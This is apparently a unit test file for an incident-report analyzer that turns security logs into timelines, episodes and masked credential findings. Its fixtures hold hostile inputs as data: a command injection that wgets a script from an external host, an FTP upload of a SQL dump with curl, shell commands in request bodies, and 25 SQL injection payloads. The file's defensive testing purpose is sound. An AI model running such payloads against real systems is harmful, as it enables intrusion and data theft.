"""Stage 11.2 (I1-I6): the incident report, from the forest to the trees. Invented fixtures only (documentation
addresses, example values)."""
import html
import json
import re
import shutil
import sys
import tempfile
import unittest
from pathlib import Path

ROOT = Path(__file__).resolve().parents[1]
sys.path.insert(0, str(ROOT))
sys.path.insert(0, str(ROOT / "tests"))

from test_anomalies import EXT, IP, access, build_case, iso  # noqa: E402
from test_mapper_stream import stream_copy  # noqa: E402

from voyager import analyzers  # noqa: E402

SECRET = "S3cretValue1"
KEYDATA = "MIIEowSECRETKEYDATA"
# the rest of a long log line around what a rule matched: not evidence, only the event
NOISE_A = "NOISEMARKA " + "queue=batch worker=alpha stage=prepare retries=0 " * 3
NOISE_B = "queue=batch worker=alpha stage=finish retries=0 " * 3 + "NOISEMARKB"
SLEEPS = [f"/p?id={i}%27%20AND%20SLEEP(5)--" for i in range(25)]


def build_chain(src):
    """build_case, plus: a command injection on web-01 that downloads from EXT, a credential in clear on web-01, an
    upload to EXT from db-01 (another source), a private key, and 25 distinct SQL injection payloads."""
    build_case(src)
    web = Path(src) / "seeds" / "01_ip" / "raw" / "web__access" / "part-0001.jsonl"
    rows = [access(41, 20, f"/cgi-bin/x.cgi?q=a;wget%20http://{EXT}/x.sh")]
    rows += [dict(access(41, 6, p), _raw=access(41, 6, p)["_raw"].replace("[x]", f"[x{i}]")) for i, p in enumerate(SLEEPS)]
    with web.open("a", encoding="utf-8") as f:
        f.write("".join(json.dumps(r) + "\n" for r in rows))
    d = Path(src) / "seeds" / "01_ip" / "raw" / "os__shell"
    d.mkdir(parents=True)
    (d / "node.json").write_text(json.dumps({"index": "os", "sourcetype": "shell"}), encoding="utf-8")
    shell = [{"_time": iso(41, 30), "host": "web-01", "index": "os", "sourcetype": "shell",
              "_raw": f"config db_password={SECRET} loaded client={IP}"},
             {"_time": iso(42, 0), "host": "db-01", "index": "os", "sourcetype": "shell",
              "_raw": f"{NOISE_A} curl -T /tmp/a.sql ftp://{EXT}/ {NOISE_B} client={IP}"},
             {"_time": iso(42, 10), "host": "db-01", "index": "os", "sourcetype": "shell",
              "_raw": f"-----BEGIN RSA PRIVATE KEY----- {KEYDATA} client={IP}"}]
    (d / "part-0001.jsonl").write_text("".join(json.dumps(r) + "\n" for r in shell), encoding="utf-8")


class IncidentReportTest(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        cls.tmp = tempfile.mkdtemp()
        src = Path(cls.tmp) / "src"
        build_chain(src)
        cls.ed = Path(cls.tmp) / "case"
        stream_copy(src, cls.ed)
        cls.out = Path(cls.tmp) / "out"
        cls.out.mkdir()
        cls.an = analyzers.discover(None)["incident"]
        cls.summary = cls.an.analyze(cls.an.events(cls.ed), cls.out,
                                     {"title": "Case: Incident report", "entities_dir": str(cls.ed)})
        raw = (cls.out / "incident_report.html").read_text(encoding="utf-8")
        cls.html_raw = raw
        cls.html = html.unescape(re.sub(r"<[^>]+>", " ", raw))
        cls.html = re.sub(r"[ \t]+", " ", cls.html)
        cls.md = (cls.out / "incident_report.md").read_text(encoding="utf-8")

    @classmethod
    def tearDownClass(cls):
        shutil.rmtree(cls.tmp, ignore_errors=True)

    def both(self):
        return (("html", self.html), ("md", self.md))

    def part(self, name, head):
        """The text of the level-2 section head, to the next one (tag-stripped for html)."""
        if name == "md":
            i = self.md.index(f"## {head}\n")
            j = self.md.find("\n## ", i + 3)
            return self.md[i:j if j >= 0 else len(self.md)]
        i = self.html_raw.index(f"<h2>{head}</h2>")
        j = self.html_raw.find("<h2>", i + 4)
        part = re.sub(r"<(?:/?(?:li|p|h\d|tr|div|ol|ul|section|details|summary|table)\b[^>]*|br\s*/?)>", "\n",
                      self.html_raw[i:j if j >= 0 else None])          # a line per block, as in the markdown
        part = re.sub(r"</?(?:a|b|code|span)\b[^>]*>", "", part)      # inline tags join their text
        return re.sub(r"[ \t]+", " ", html.unescape(re.sub(r"<[^>]+>", " ", part)))

    def test_discovered_with_its_outputs(self):
        self.assertEqual(self.an.title, "Incident report")
        self.assertEqual(set(self.an.outputs), {"incident_report.html", "incident_report.md", "incident_events.xlsx",
                                                "incident_facts.json"})
        self.assertTrue(isinstance(self.summary, dict))

    def test_layers_from_the_forest_to_the_trees(self):
        # spec R7: the scenario, the timeline and its table, the episode cards, then their evidence and references
        heads = ("What happened", "Timeline and episodes", "Episodes", "Credentials found", "Indicators",
                 "Recommended actions", "Scope and limits")
        for name, mark in (("md", "\n## {}\n"), ("html", "<h2>{}</h2>")):
            text = self.md if name == "md" else self.html_raw
            with self.subTest(name):
                pos = [text.find(mark.format(h)) for h in heads]
                self.assertTrue(all(p >= 0 for p in pos), list(zip(heads, pos)))
                self.assertEqual(pos, sorted(pos))

    def summary_of(self, text):
        return self.part("md" if text is self.md else "html", "What happened")

    def test_summary_names_the_entry_point(self):
        for name, text in self.both():
            with self.subTest(name):
                # Z (owner, 2026-12-11): how it started is the scenario's first episode, told in words. The key
                # address's 06:00 spike on the web server holds web-01 only as a value steady in its source (not a
                # driver, nothing first seen): it links nothing, so the scenario opens with the SQL injection
                line = next(x for x in self.summary_of(text).splitlines() if "How it started" in x or
                            "the scenario begins" in x)
                self.assertIn("2026-10-21 17:05", line)
                self.assertIn("SQL injection", line)
                self.assertIn("web-01", line)
                self.assertIn("begins with E3", line)
                # The command injection in build_chain was only sent in a request ("not shown to have run"),
                # so SQL injection is named as the suspected opening mechanism without claiming verified entry.
                self.assertIn("suspected mechanism", line)
                self.assertNotIn("06:00", line)

    def test_summary_answers_what_ran_leaked_and_left(self):
        # owner, 2026-12-10: tell how it was compromised, whether credentials leaked or only remote commands ran,
        # and what suspicious activity it triggered
        for name, text in self.both():
            with self.subTest(name):
                lines = self.summary_of(text).splitlines()

                def line(label):
                    return next(x for x in lines if label in x)
                self.assertIn("Command injection", line("Commands"))
                self.assertIn("web-01", line("Commands"))
                self.assertIn("db_password", line("Credentials in clear"))
                self.assertIn("private key", line("Credentials in clear"))
                self.assertIn("after the first command", line("Credentials in clear"))
                self.assertIn("ET WEB_SERVER SQL Injection Attempt: 1 alert (E2).", line("IDS alerts"))
                self.assertNotIn("Not seen", self.summary_of(text))

    def test_summary_shows_the_command_and_whether_it_ran(self):
        # whether only remote commands ran is read from the command itself, not from a count of patterns; a command
        # injected in a request is an attempt, not one shown to have run
        for name, text in self.both():
            with self.subTest(name):
                cmd = next(x for x in self.summary_of(text).splitlines() if "Commands" in x and "parameter" in x)
                self.assertIn("1 event was sent in a request, not shown to have run", cmd)
                self.assertIn(f"wget http://{EXT}/x.sh", cmd)
                self.assertIn("in parameter q of /cgi-bin/x.cgi", cmd)   # where it sat: run, or only carried

    def test_credentials_are_named_with_the_host_they_appeared_on(self):
        # kinds and hosts listed apart paired db_password with db-01, where only the key appeared
        for name, text in self.both():
            with self.subTest(name):
                cred = next(x for x in self.summary_of(text).splitlines() if "Credentials in clear" in x
                            and "db_password" in x)
                self.assertIn("db_password on web-01", cred)
                self.assertIn("private key on db-01", cred)

    def test_data_taken_out_shows_what_left_and_where(self):
        # the rule's title said a tool may have run, not what was taken or where it went
        for name, text in self.both():
            with self.subTest(name):
                out = next(x for x in self.summary_of(text).splitlines() if "Data taken out" in x and "curl" in x)
                self.assertIn(f"curl -T /tmp/a.sql ftp://{EXT}/", out)
                self.assertNotIn("50.0 MB", out)       # 14.4: a byte spike is a change, not data taken out
                self.assertNotIn("Dump, archive or upload tool", out)
                self.assertNotIn("…", out)

    def test_sources_read_include_the_sources_of_every_step(self):
        for name, text in self.both():
            with self.subTest(name):
                read = next(x for x in self.part(name, "Scope and limits").splitlines() if "Sources read" in x
                            and "·" in x)
                self.assertIn("os · shell", read)

    def test_a_single_moment_is_one_time_not_a_range(self):
        for name, text in self.both():
            with self.subTest(name):
                cmd = next(x for x in self.summary_of(text).splitlines() if "Commands" in x and "parameter" in x)
                self.assertIn("at 2026-10-21 17:20:00 UTC", cmd)
                self.assertNotIn("to 2026-10-21 17:20:00 UTC", cmd)
                self.assertIn("when: 2026-10-21 17:20:00 UTC; 1 event;", self.part(name, "Episodes"))

    def test_spikes_and_new_sources_are_changes_not_detections(self):
        # spec R6: one episode model; a spike or a new source is an episode of kind change, a matched rule one of
        # kind detection
        table = self.part("md", "Timeline and episodes")
        rows = {r.split(" | ")[0].strip("| "): r for r in table.splitlines() if r.startswith("| E")}
        self.assertIn("| a spike of the events of 203.0.113.7 in this source | change |", rows["E1"])
        self.assertIn("| first events of 203.0.113.7 in this source, with a spike (+1 detection) | change |",
                      rows["E2"])
        self.assertIn("| Command injection | detection |", rows["E4"])
        for name, text in self.both():
            with self.subTest(name):
                cards = self.part(name, "Episodes")
                self.assertIn("E1: Event spike in web · access", cards)
                self.assertIn("E2: New source with a spike in ids · suricata", cards)

    def test_context_detail_does_not_repeat_the_when_column(self):
        # field digest v8: "+X | ... | first event <time>, N h after the period starts; ..."
        for name, text in self.both():
            with self.subTest(name):
                cards = self.part(name, "Episodes")
                self.assertIn("busiest hour in its opening window", cards)
                self.assertNotIn("first event 20", cards)
                self.assertNotIn("after the period starts", cards)

    def test_volume_in_bytes_not_events(self):
        for name, text in self.both():
            with self.subTest(name):
                self.assertNotIn("50,000,000 events", text)
                self.assertIn("50.0 MB", text)

    def test_phases_in_kill_chain_order(self):
        for name, text in self.both():
            with self.subTest(name):
                acts = self.part(name, "Recommended actions")
                order = ["Initial access", "Execution", "Credential access", "Collection and exfiltration"]
                pos = [acts.find(p) for p in order]
                self.assertTrue(all(p >= 0 for p in pos), list(zip(order, pos)))
                self.assertEqual(pos, sorted(pos))

    def test_links_state_their_evidence(self):
        # an episode follows another through the most specific entity they share, named once; time alone links
        # nothing
        for name, text in self.both():
            with self.subTest(name):
                story = self.summary_of(text)
                upload = next(x for x in story.splitlines() if "E6 · " in x)
                self.assertIn(f"follows E4, shown via {EXT}", upload)
                self.assertNotIn(f"ftp://{EXT}/", upload)                # one entity, the most specific
                cred = next(x for x in story.splitlines() if "E5 · " in x)
                self.assertIn("follows E4, shown via web-01", cred)
                cards = self.part(name, "Episodes")
                self.assertIn(f"follows E4 (Command injection), 40 min later, shown via {EXT}", cards)
                self.assertNotIn("most likely led to", text)

    def test_every_payload_decoded_and_none_capped(self):
        for name, text in self.both():
            with self.subTest(name):
                self.assertIn("UNION SELECT password FROM users", text)
                self.assertIn(f"wget http://{EXT}/x.sh", text)
                for i in range(25):
                    self.assertIn(f"{i}' AND SLEEP(5)--", text)
                self.assertIn("ET WEB_SERVER SQL Injection Attempt", text)

    def test_credentials_and_keys_masked(self):
        # Release 13.1 (L2): values in clear appear only in "Credentials found", the key material nowhere
        html_rest = re.sub(r"<h2>Credentials found</h2>.*?</table>", "", self.html_raw, flags=re.S)
        a = self.md.find("## Credentials found")
        md_rest = self.md[:a] + self.md[self.md.find("\n## ", a + 1):]
        self.assertGreaterEqual(a, 0)
        self.assertIn(SECRET, self.md[a:])
        for name, text in (("html", html_rest), ("md", md_rest)):
            with self.subTest(name):
                self.assertNotIn(SECRET, text)
                self.assertNotIn(KEYDATA, text)
        for name, text in (("html", self.html_raw), ("md", self.md)):
            with self.subTest(name):
                self.assertNotIn(KEYDATA, text)
                self.assertIn("db_password=", text)
                self.assertIn("BEGIN RSA PRIVATE KEY", text)

    def test_indicators_listed_without_the_investigated_value(self):
        for name, text in self.both():
            with self.subTest(name):
                ind = self.part(name, "Indicators")
                self.assertIn(EXT, ind)
                self.assertIn("db-01", ind)
                self.assertNotIn("203.0.113.7", ind)
                if name == "md":                              # grouped by the episodes that hold them
                    self.assertIn("| E4, E6 | ip |", ind)

    def test_scope_states_criteria_and_inference(self):
        for name, text in self.both():
            with self.subTest(name):
                scope = self.part(name, "Scope and limits")
                self.assertIn("web · access", scope)
                self.assertIn("UNION SELECT", scope)          # the SQL injection rule's criterion
                self.assertIn("inferred", scope)

    def test_evidence_is_what_matched_not_the_whole_event(self):
        # owner, 2026-12-10: the steps showed every related event in full, not the relevant part
        for name, text in self.both():
            with self.subTest(name):
                cards = self.part(name, "Episodes")
                self.assertIn(f"curl -T /tmp/a.sql ftp://{EXT}/", cards)
                self.assertNotIn("NOISEMARK", cards)
                self.assertNotIn("Events (", cards)

    def test_payloads_isolated_and_grouped_by_pattern(self):
        # owner, 2026-12-10: isolate the payloads first, not the raw event, so the pattern shows without reading
        for name, text in self.both():
            with self.subTest(name):
                cards = self.part(name, "Episodes")
                sqli = cards[cards.find("E3: SQL injection"):cards.find("E4: Command injection")]
                self.assertNotIn("HTTP/1.1", sqli)                      # the parameter's value, not the request
                self.assertRegex(sqli, r"25x\W+N' AND SLEEP\(N\)--")    # 25 payloads, one pattern
                self.assertRegex(sqli, r"in parameter id of /p,")
                self.assertIn("1' UNION SELECT password FROM users--", sqli)

    def test_a_patterns_payloads_are_folded_in_the_markdown(self):
        # less is better: the pattern line already says 25 distinct payloads; each stays one click away
        cards = self.part("md", "Episodes")
        fold = cards[cards.find("<details>"):cards.find("</details>")]
        self.assertIn("<summary>The 25 payloads</summary>", fold)
        for i in range(25):
            self.assertIn(f"{i}' AND SLEEP(5)--", fold)

    def test_a_fold_does_not_repeat_what_its_payloads_share(self):
        # less is better: 25 lines of "1x, first <same time>" repeat what the pattern line already says
        cards = self.part("md", "Episodes")
        fold = cards[cards.find("<details>"):cards.find("</details>")]
        self.assertNotIn("x, first", fold)
        self.assertIn("- `7' AND SLEEP(5)--`", fold)
        hfold = self.html_raw[self.html_raw.find("The 25 payloads"):]
        hfold = hfold[:hfold.find("</details>")]
        self.assertNotIn("x, first", hfold)
        self.assertIn("7&#x27; AND SLEEP(5)--", hfold.replace("&#39;", "&#x27;"))

    def test_scope_lines_end_with_a_period(self):
        scope = self.part("md", "Scope and limits")
        self.assertRegex(scope, r"- \*\*Sources read\*\*: [^\n]*\.\n")
        for line in scope.splitlines()[1:]:          # the criteria too
            if line.startswith("- "):
                self.assertTrue(line.endswith("."), line)

    def test_the_changes_action_names_its_episodes(self):
        acts = self.part("md", "Recommended actions")
        self.assertNotIn("Spread", acts)
        self.assertIn("- **New sources and spikes (E1, E2, E8)**: ", acts)

    def test_whole_events_in_a_folded_appendix(self):
        tail = self.html[self.html.find("Scope and limits"):]
        self.assertIn("Events behind each episode", tail)
        self.assertIn("NOISEMARKA", tail)
        self.assertIn("NOISEMARKB", tail)
        self.assertRegex(self.html_raw, r'<section class="events">')
        print_css = re.search(r"@media print\{[^@]*", self.html_raw).group(0)   # a printed or shared PDF leaves them out
        self.assertIn(".events,", print_css)
        self.assertNotIn("Events behind each", self.md)

    def test_the_only_script_draws_the_timeline(self):
        # spec R7: the timeline's filters and zoom are the report's one script, written without markup sinks
        from voyager.analyzers.incident import timechart
        scripts = re.findall(r"<script>(.*?)</script>", self.html_raw, re.S)
        self.assertEqual(scripts, [timechart.SCRIPT])
        for sink in ("inner" + "HTML", "outer" + "HTML", "insertAdjacent" + "HTML", "document." + "write"):
            self.assertNotIn(sink, scripts[0])
        self.assertIn("<details", self.html_raw)


class EvidenceTextTest(unittest.TestCase):
    """Field digest, 2026-12-10: an Authorization header kept its credential (the scheme word was masked), and a
    match followed by one long token showed no context at all."""

    def test_a_process_record_shows_the_command_line_it_ran(self):
        # field digest v6: an audit record of a shell read `… /bin/bash","pid":N}},"EXECVE":{"argc":N,"A …`
        from voyager.analyzers import incident
        raw = json.dumps({"ID": "1764590000.123:456", "SYSCALL": {"exe": "/bin/bash", "pid": 3473184, "uid": 33},
                          "EXECVE": {"argc": 3, "ARGV": ["bash", "-c", "id; uname -a"]}})
        self.assertEqual(incident.isolate(raw, "web.cmd"), ("bash -c id; uname -a", "run as a process"))

    def test_the_credential_after_an_auth_scheme_is_masked(self):
        from voyager.analyzers import incident
        cred = "dXNlcjpwYXNzd29yZDEyMzQ1Njc4OTA="
        for text in (f"curl -H 'Authorization: Basic {cred}' https://example.com/",
                     f'"authorization":"Bearer {cred}"', f"header Bearer {cred} sent",
                     # field digest v6: a scheme the mask did not know kept the credential after it
                     f"curl, -sk, -H, Authorization: ApiKey {cred}, https://example.com/",
                     f"Authorization: Custom-Scheme {cred}"):
            with self.subTest(text=text):
                out = incident.mask(text)
                self.assertNotIn(cred, out)
                self.assertIn("****", out)

    def test_a_secret_joined_to_the_account_in_a_user_field_is_masked(self):
        from voyager.analyzers import incident
        # field digest 23: '"username":"<account>:<secret>"' kept the secret after the account's colon
        for text, kept in (('{"password":"x1","username":"jdoe:Summer2026q"}', '"username":"jdoe:****"'),
                           ("login=svc-app:9f8e7d6c5b4a&x=1", "login=svc-app:****"),
                           ('"user": "CORP\\\\jdoe:Summer2026q"', '"user": "CORP\\\\jdoe:****"')):
            with self.subTest(text=text):
                out = incident.mask(text)
                self.assertNotIn("Summer2026q", out)
                self.assertNotIn("9f8e7d6c5b4a", out)
                self.assertIn(kept, out)
        self.assertEqual(incident.mask('"user":"jdoe"'), '"user":"jdoe"')

    def test_a_match_outside_the_request_line_is_not_the_request(self):
        # field digest: a command in a POST body showed as "/v1/chat/completions in the request"
        from voyager.analyzers import incident
        raw = 'POST /v1/chat/completions HTTP/1.1 body={"cmd":"x; /bin/sh -c id"}'
        payload, where = incident.isolate(raw, "web.cmd")
        self.assertIn("/bin/sh -c id", payload)
        self.assertNotIn("/v1/chat/completions", payload)
        # a command carried by a request is not one that ran: the request that carried it stays named
        self.assertEqual(where, "outside the URL of POST /v1/chat/completions")

    def test_a_structured_request_record_names_the_request_that_carried_a_match(self):
        # field digest v9: 12 of 14 command matches in JSON request records (method and uri fields, no request line)
        # said nothing of where they sat, so commands sent in a request body read as commands run
        from voyager.analyzers import incident
        rec = {"@timestamp": "2026-10-21T17:00:00Z", "client_ip": "203.0.113.7", "host": "api.example.org",
               "method": "POST", "uri": "/v1/chat/completions", "action": "allowed", "user_agent": "python/3"}
        payload, where = incident.isolate(json.dumps(dict(rec, body="text x; /bin/sh -c id")), "web.cmd")
        self.assertIn("/bin/sh -c id", payload)
        self.assertEqual(where, "outside the URL of POST /v1/chat/completions")
        payload, where = incident.isolate(json.dumps(dict(rec, uri="/run?q=a;wget http://203.0.113.9/x")),
                                          "web.cmd")
        self.assertEqual((payload, where), ("a;wget http://203.0.113.9/x", "in parameter q of /run"))

    def test_an_upload_match_is_one_command(self):
        # field digest v9: "curl ... -T" matched from the first curl of a long field to a later command's upload,
        # and the evidence was the whole span
        from voyager.analyzers import incident
        text = ("history: curl -sk https://example.org/a -o /tmp/a; ls -la /tmp; " + "echo step; " * 30
                + "curl -T /tmp/a.sql ftp://203.0.113.9/ done")
        out = incident.excerpt(text, "leak.tool")
        self.assertTrue(out.startswith("… curl -T /tmp/a.sql"), out)

    def test_escaped_line_breaks_read_as_spaces(self):
        # field digest: a JSON body inside a JSON event showed "python3 -V\\n[2] /usr/bin/perl"
        from voyager.analyzers import incident
        out = incident.excerpt('{"m":"x; python3 -V\\n[2] /usr/bin/perl -e 1\\\\n- next"}', "web.cmd")
        self.assertIn("python3 -V [2] /usr/bin/perl -e 1 - next", out)

    def test_escaping_backslashes_read_as_one(self):
        # field digest v12: a JSON body inside a JSON event showed "-u, corp\\\\\\\\\\\\\\\\jdoe:****"
        from voyager.analyzers import incident
        out = incident.excerpt('{"m":"curl, -u, corp' + "\\" * 16 + 'jdoe:S3cretPass1, https://example.org/"}',
                               "leak.secret")
        self.assertIn("-u, corp\\jdoe:****", out)

    def test_windows_paths_keep_their_backslashes(self):
        from voyager.analyzers import incident
        out = incident.excerpt(r"run cmd /c dir C:\new\tools\n1", "web.cmd")
        self.assertIn(r"C:\new\tools\n1", out)

    def test_context_kept_when_no_space_follows_the_match(self):
        from voyager.analyzers import incident
        text = "x /bin/bash," + ",".join(f"arg{i}" for i in range(40))
        out = incident.excerpt(text, "web.cmd")
        self.assertIn("/bin/bash,arg0,arg1", out)
        self.assertLess(len(out), len(text))


class SummaryPartsTest(unittest.TestCase):
    def step(self, n, title, patterns=()):
        return {"n": n, "f": {"title": title, "t0": 0}, "patterns": [{"items": [(p, 1, 0) for p in patterns]}]}

    def test_commands_are_told_apart_by_how_they_were_seen(self):
        # owner: tell whether commands ran or the account was only used for remote calls; field digest v9 mixed
        # processes a host ran with commands sent in request bodies under one "Commands run"
        from voyager.analyzers import incident

        def g(text, count, where):
            return {"pattern": text, "items": [(text, count, 0)], "count": count, "where": where}
        s = {"n": 2, "f": {"title": "Command injection", "t0": 0},
             "patterns": [g("curl -s x", 4, "run as a process"), g("id", 1, "run as a process"),
                          g("a; id", 2, "outside the URL of POST /v1/x"), g("b | sh", 1, "")]}
        self.assertEqual(incident.how_commands_were_seen([s]),
                         '5 events ran as processes, most common "curl -s x" and 1 other pattern; 2 events were sent '
                         'in requests, not shown to have run: "a; id" outside the URL of POST /v1/x; 1 event was '
                         'seen in a log: "b | sh"')

    def test_ids_alerts_are_not_commands(self):
        # field digest v12: IDS alerts of the execution and persistence phases were counted under "Commands" as
        # commands seen in logs; they have their own line
        from voyager.analyzers import incident

        def st(n, rule, title, phase, sigs=None):
            g = {"pattern": f"p{n}", "items": [(f"p{n}", 1, 0)], "count": 1, "where": "run as a process"}
            return {"n": n, "phase": phase, "hosts": ["web-01"], "sigs": sigs or {}, "patterns": [g],
                    "f": {"title": title, "rule": rule, "t0": 100.0 + n, "t1": None, "source": "os · shell"}}
        steps = [st(1, "web.cmd", "Command injection", "execution"),
                 st(2, "ids.alert", "IDS alert", "execution", {"Exec in HTTP POST": 3})]
        lines = dict(incident.summary({}, {"steps": steps, "context": [], "entry": None, "sign": None, "episodes": {"start": None, "all": [], "chain": [], "threads": []}}))
        self.assertIn("(1)", lines["Commands"])
        self.assertNotIn("IDS alert", lines["Commands"])
        self.assertIn("Exec in HTTP POST: 3 alerts (2).", lines["IDS alerts"])

    def test_credential_kinds_are_named_from_the_masked_evidence(self):
        from voyager.analyzers import incident
        s = self.step(1, "Credentials in clear", ["curl -H 'Authorization: Basic ****' http://example.org/",
                                                   "key AKIA**** app_pass=****", "[key material removed]"])
        self.assertEqual(incident.cred_kinds([s]),
                         ["Authorization header", "app_pass", "access key ID", "private key"])
        s = self.step(1, "Credentials in clear", [incident.mask("-H, Authorization: ApiKey dXNlcjpwYXNzd29yZDEyMzQ=")])
        self.assertEqual(incident.cred_kinds([s]), ["Authorization header"])

    def test_a_command_line_password_is_masked_and_named_by_its_account(self):
        # field digest v9, 2026-12-10: the account's password given to curl -u showed in clear, as a command only
        from voyager.analyzers import incident
        text = incident.mask("curl -s --ntlm -u CORP\\jdoe:Winter2026@x -H Host: example.org https://example.org/")
        self.assertNotIn("Winter2026", text)
        self.assertIn("-u CORP\\jdoe:**** -H", text)
        s = self.step(1, "Credential in clear", [text])
        self.assertEqual(incident.cred_kinds([s]), ["password of CORP\\jdoe"])

    def test_a_secret_given_to_a_command_option_after_a_space_is_masked(self):
        # the space-separated forms the key=value and key: value rules leave: --token val, --password val, and -p
        # val when the same command gives an account (-u, -U, --user) or runs sshpass
        from voyager import pivot_graph
        from voyager.analyzers import incident
        for raw, secret, kept in (
                ("tool --token 0a1b2c3d4e5f --password Winter2026 --api-key k-1234 run", "Winter2026",
                 "tool --token **** --password **** --api-key **** run"),
                ("psexec \\\\host01 -u EXAMPLE\\bob -p Summer2026! cmd.exe", "Summer2026!",
                 "-u EXAMPLE\\bob -p **** cmd.exe"),
                ("sshpass -p Autumn2026 ssh bob@host01", "Autumn2026", "sshpass -p **** ssh"),
                ("mysql -u root --password hunter2x -h db01", "hunter2x", "--password **** -h db01")):
            with self.subTest(raw=raw):
                text = incident.mask(raw)
                self.assertNotIn(secret, text)
                self.assertIn(kept, text)
                self.assertNotIn(secret, pivot_graph.redact(raw))      # the one masker the app uses everywhere
        for raw in ("mkdir -p /tmp/work", "ssh -p 2222 bob@host01", "tool --password $pw",
                    "Set-LocalUser -Password (Read-Host -AsSecureString)", "tool --token-file /etc/t.txt"):
            with self.subTest(raw=raw):
                self.assertEqual(incident.mask(raw), raw)               # not a secret: never masked

    def test_a_password_field_is_named_by_the_account_beside_it(self):
        # field digest v21: '… password":"****","username":"x:…' read "password on <hosts>", no account named
        from voyager.analyzers import incident
        s = self.step(1, "Credential in clear", ['… password":"****","username":"jdoe:0a1b2c3d4e5f60 …',
                                                  'user=asmith&passwd=**** HTTP/1.1', "db_password=****"])
        self.assertEqual(incident.cred_kinds([s]), ["password of jdoe", "passwd of asmith", "db_password"])

    def test_a_pattern_keeps_the_hosts_of_each_payload(self):
        from voyager.analyzers import incident
        gs = incident.patterns({("curl -u a1:**** x", "run as a process"): [2, 5.0, {"app-01"}],
                                ("curl -u a2:**** x", "run as a process"): [1, 6.0, {"web-01", "app-01"}]})
        self.assertEqual(gs[0]["hosts_of"], {"curl -u a1:**** x": ["app-01"], "curl -u a2:**** x": ["app-01", "web-01"]})

    def test_a_credential_is_named_with_the_hosts_of_its_own_evidence(self):
        # synthetic render, 11.15: a step's curl -u on app-01 and its db_password on web-01 both read "on app-01,
        # web-01": the hosts were the step's, not the evidence's
        from voyager.analyzers import incident
        s = {"n": 1, "hosts": ["app-01", "web-01"],
             "patterns": [{"items": [("curl -u CORP\\jdoe:**** x", 1, 0), ("db_password=****", 1, 0)],
                           "hosts_of": {"curl -u CORP\\jdoe:**** x": ["app-01"], "db_password=****": ["web-01"]}}]}
        self.assertEqual(incident.creds_by_host([s]), "password of CORP\\jdoe on app-01, db_password on web-01")

    def test_credentials_are_told_by_where_they_were_disclosed(self):
        # owner, 2026-12-11: credentials in clear are sensitive, but not the same depending on where they were
        # disclosed: the record that showed each one (a command line, a request, a log) says who had it and who can
        # read it
        from voyager.analyzers import incident

        def st(n, src, t0, where, payload, host):
            g = {"pattern": payload, "where": where, "count": 1, "first": t0, "items": [(payload, 1, t0)],
                 "hosts_of": {payload: [host]}}
            return {"n": n, "phase": "credentials", "hosts": [host], "sigs": {}, "patterns": [g],
                    "f": {"title": "Credential in clear", "rule": "leak.secret", "t0": t0, "t1": None, "source": src}}
        steps = [st(1, "app · json", 100.0, "", 'password":"****","username":"jdoe', "db-01"),
                 st(2, "os · shell", 200.0, "run as a process", "curl -u CORP\\asmith:**** x", "app-01"),
                 st(3, "web · waf", 300.0, "outside the URL of POST /api", "curl -u CORP\\asmith:**** y", "web-01"),
                 st(4, "web · proxy", 400.0, "in parameter key of /x", "api_key=****", "web-02")]
        line = dict(incident.summary({}, {"steps": steps, "context": [], "entry": None, "sign": None, "episodes": {"start": None, "all": [], "chain": [], "threads": []}}))[
            "Credentials in clear"]
        parts = line.split("; ")
        self.assertTrue(parts[0].startswith("in log records of app · json, written into those logs (anyone who can "
                                            "read them has it): password of jdoe on db-01"), parts[0])
        self.assertTrue(parts[1].startswith("on process command lines logged by os · shell, held by whoever ran them "
                                            "(visible to other users of the host while they run, and kept in its "
                                            "audit logs and shell history): password of CORP\\asmith on app-01"),
                        parts[1])
        self.assertTrue(parts[2].startswith("in request bodies or headers logged by web · waf, held by whoever sent "
                                            "them (kept only where request bodies are logged): password of "
                                            "CORP\\asmith on web-01"), parts[2])
        self.assertTrue(parts[3].startswith("in request URLs logged by web · proxy, held by whoever sent them (kept in "
                                            "the logs of every server and proxy they passed): api_key on web-02"),
                        parts[3])
        self.assertIn("first at", parts[4])

    def test_an_account_named_in_two_cases_is_one_credential(self):
        # field digest v13: CORP\x and corp\x, the same Windows account, were two credentials
        from voyager.analyzers import incident
        s = self.step(1, "Credential in clear", ["curl -u CORP\\jdoe:**** x", "curl -u corp\\jdoe:**** y"])
        self.assertEqual(incident.cred_kinds([s]), ["password of CORP\\jdoe"])

    def test_a_password_in_a_command_step_is_a_credential_in_clear(self):
        # field digest v13: the investigated account's password, given to curl -u in processes of a "Command
        # injection" step, was missing from "Credentials in clear": did it leak the passwords?
        from voyager.analyzers import incident
        g = {"pattern": "curl -u CORP\\jdoe:**** x", "items": [("curl -u CORP\\jdoe:**** x", 4, 0)], "count": 4,
             "where": "run as a process"}
        s = {"n": 1, "phase": "execution", "hosts": ["app-01"], "sigs": {}, "patterns": [g],
             "f": {"title": "Command injection", "rule": "web.cmd", "t0": 100.0, "t1": None, "source": "os · shell"}}
        lines = dict(incident.summary({}, {"steps": [s], "context": [], "entry": None, "sign": None, "episodes": {"start": None, "all": [], "chain": [], "threads": []}}))
        self.assertIn("password of CORP\\jdoe on app-01", lines["Credentials in clear"])
        self.assertIn("(1)", lines["Commands"])
        self.assertNotIn("credentials", lines.get("Not seen", ""))
        self.assertNotIn("after the first command", lines["Credentials in clear"])   # given to it, not after it


class AlertPhaseTest(unittest.TestCase):
    def test_an_alert_names_the_phase_its_signature_describes(self):
        # field digest v8: a web shell command, a runtime exec and a cmdlet in a response read "Other network alerts"
        from voyager.analyzers import incident
        cases = {"Webshell command =dir%20": "persistence",
                 "Inbound Java Runtime Exec in HTTP POST": "execution",
                 "Powershell ScheduledTasks cmdlet Get-ScheduledTask command in HTTP Body Response": "execution",
                 "bin bash base64 encoded Remote Code Execution": "access",
                 "Possible port scan": "probing",
                 "Known botnet beacon": "c2",
                 "Unusual TLS version": "network"}
        got = {sig: incident.phase_of({"rule": "ids.alert", "signature": sig}) for sig in cases}
        self.assertEqual(got, cases)


class PersistencePhaseTest(unittest.TestCase):
    def test_only_a_web_shell_reads_as_a_web_shell(self):
        # a service installed is a Windows service (T1543.003); a PowerShell autostart (scheduled task, service, WMI
        # event subscription, Run key) is its own techniques; T1505.003 and "web roots" stay with web shells
        from voyager.analyzers import incident
        service = incident.PHASE[incident.phase_of({"rule": "win.service"})]
        self.assertEqual(service[1:3], ("Persistence", "T1543.003"))
        self.assertIn("binary path", service[3])
        auto = incident.PHASE[incident.phase_of({"rule": "ps.persistence"})]
        self.assertEqual(auto[1:3], ("Persistence", "T1053.005, T1543.003, T1546.003, T1547.001"))
        self.assertIn("Run keys", auto[3])
